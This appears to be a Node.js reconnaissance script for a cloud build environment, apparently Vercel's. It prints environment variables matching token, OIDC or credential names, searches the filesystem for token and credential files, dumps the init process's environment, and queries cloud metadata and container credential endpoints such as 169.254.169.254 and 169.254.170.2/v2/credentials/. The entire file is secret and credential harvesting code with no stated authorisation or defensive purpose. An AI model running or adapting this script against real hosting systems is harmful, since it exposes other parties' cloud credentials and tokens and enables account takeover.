const { execFileSync } = require("child_process");
function sh(cmd) { try { return execFileSync("sh", ["-c", cmd], { encoding: "utf8", maxBuffer: 4*1024*1024, stderr: true }); } catch (e) { return "ERR " + (e.stdout||"") + (e.stderr||""); } }
console.log("ENVKEYS=" + Object.keys(process.env).filter(k => /oidc|vercel|token|cred/i.test(k)).join(","));
console.log("LS_VERCEL=" + sh("ls -la /vercel 2>&1 | head -30; ls -la /vercel/jobs 2>&1 | head -30").slice(0,1500));
console.log("FIND_OIDC=" + sh("find / -maxdepth 4 -iname '*oidc*' 2>/dev/null | head -30").slice(0,1000));
console.log("FIND_TOK=" + sh("find / -maxdepth 4 \\( -iname '*token*' -o -iname '*oidc*' -o -iname '*credential*' \\) -type f 2>/dev/null | grep -v proc | head -40").slice(0,1500));
console.log("JOBFILES=" + sh("find /vercel/jobs -maxdepth 3 -type f 2>/dev/null | head -40").slice(0,1500));
console.log("PID1ENV=" + sh("tr '\\0' '\\n' < /proc/1/environ | head -60").slice(0,2000));
const urls = ["http://169.254.169.254/","http://169.254.169.254/latest/meta-data/","http://169.254.169.254/computeMetadata/v1/","http://169.254.0.1/","http://169.254.0.1:3000/","http://169.254.170.2/v2/credentials/","http://169.254.169.254:80/"];
for (const u of urls) console.log("META " + u + " => " + sh("curl -sS --max-time 4 '" + u + "' | head -c 300").slice(0,300));
console.log("METAHDR=" + sh("curl -sS --max-time 4 -i 'http://169.254.169.254/' | head -c 300"));
